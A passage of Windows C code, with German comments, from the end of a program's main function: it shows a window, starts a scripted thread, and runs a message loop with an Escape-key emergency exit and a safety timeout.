    SetForegroundWindow(g_main);
    UpdateWindow(g_main);

    RegisterHotKey(NULL, 1, MOD_NOREPEAT, VK_ESCAPE);        /* Notausgang */
    SetTimer(g_main, 1, 150000, NULL);                       /* Sicherheits-Timeout */
    HANDLE th = CreateThread(NULL, 0, script, NULL, 0, NULL);
    if (th) CloseHandle(th);

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0) > 0) {
        if (msg.message == WM_HOTKEY) {
            if (g_stage == 2) quit();
            InterlockedExchange(&g_skip, 1);                 /* -> springt zur Aufloesung */
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    quit();
    return 0;
}
